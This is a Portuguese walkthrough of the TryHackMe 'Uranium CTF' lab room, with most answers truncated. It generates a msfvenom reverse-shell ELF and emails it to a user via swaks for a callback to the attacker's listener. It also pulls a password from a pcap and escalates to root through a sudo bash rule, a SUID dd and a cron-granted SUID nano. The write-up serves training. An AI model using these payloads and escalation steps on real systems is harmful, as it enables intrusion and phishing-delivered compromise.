# Uranium CTF

Sala: [Uranium CTF](https://tryhackme.com/room/uranium) · Categoria: Challenge

## 1. Reconhecer os serviços

Inicie apenas a Lab Machine e use a Kali local conectada à VPN. Enumere `IP` com `nmap -sC -sV -p- IP`. Os serviços relevantes são SSH (22), SMTP (25) e HTTP (80). Consulte as pistas públicas indicadas na descrição da sala para identificar o domínio e o endereço de correio do funcionário; não interaja com a conta social.

## 2. Preparar o anexo

Confirme no SMTP que o destinatário existe com `nc IP 25` e `VRFY hakanbey`. A rotina do laboratório abre anexos recebidos. Na Kali, crie um executável ELF de conexão de retorno, por exemplo com `msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP_DA_KALI LPORT=PORTA -f elf -o application`, e abra um listener com `nc -lvnp PORTA`.

## 3. Obter acesso inicial

Envie o anexo chamado `application` ao endereço identificado, usando `swaks --server IP --port 25 --from remetente@uranium.thm --to hakanbey@uranium.thm --attach application --body 'Veja o aplicativo'`. Aguarde a execução agendada e confirme a conta no shell com `id`. Se necessário, estabilize a sessão com `python3 -c 'import pty; pty.spawn("/bin/bash")'`.

## Pergunta 3 - `user_1.txt`

Leia `/home/hakanbey/user_1.txt`.

Resposta: `thm...`

## Pergunta 1 - Senha do chat

Examine o executável `chat_with_kral4` e procure capturas em `/var/log`; o arquivo `hakanbey_network_log.pcap` contém uma conversa anterior. Transfira-o temporariamente para a Kali e use `tshark -r arquivo.pcap -q -z follow,tcp,ascii,0` ou o fluxo TCP do Wireshark para identificar a senha do aplicativo.

Resposta: `MBM...`

## Pergunta 2 - Senha de hakanbey

Execute `/home/hakanbey/chat_with_kral4` com a senha encontrada. Conduza a conversa até `kral4` perguntar se o usuário esqueceu a senha; responda afirmativamente e anote a senha revelada de `hakanbey`. Use-a para uma sessão SSH estável e para `sudo -l`.

Resposta: `Mys...`

## Pergunta 4 - `user_2.txt`

A regra sudo permite `/bin/bash` como `kral4`. Execute `sudo -u kral4 /bin/bash`, confirme com `id` e leia `/home/kral4/user_2.txt`.

Resposta: `thm...`

## Pergunta 5 - `web_flag.txt`

Inspecione os binários SUID com `find / -perm -4000 -type f 2>/dev/null`. O `/bin/dd` pertence a `web`, é executável pelo grupo `kral4` e preserva o UID efetivo. Leia `/var/www/html/web_flag.txt` com `/bin/dd if=/var/www/html/web_flag.txt`.

Resposta: `thm...`

## Preparação para a flag final - Arquivo monitorado

Leia `/var/mail/kral4`: a mensagem de `root` descreve uma autorização temporária para reparar `index.html` com uma cópia de `nano` no diretório pessoal. Copie `/bin/nano` para `/home/kral4/nano` antes de alterar a página.

## 9. Acionar a rotina privilegiada

Use o `dd` SUID para modificar a página de teste: `printf 'pagina alterada' | /bin/dd of=/var/www/html/index.html`. Aguarde a rotina de monitoramento, confira a nova mensagem em `/var/mail/kral4` e verifique `ls -l /home/kral4/nano` até a cópia aparecer como pertencente a `root` com SUID.

## Pergunta 6 - `root.txt`

Abra `/root/root.txt` com `/home/kral4/nano /root/root.txt` e leia a última flag no editor. Saia sem salvar alterações. Encerre a Lab Machine e exclua o anexo ELF e o PCAP temporário da Kali.

Resposta: `thm...`

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
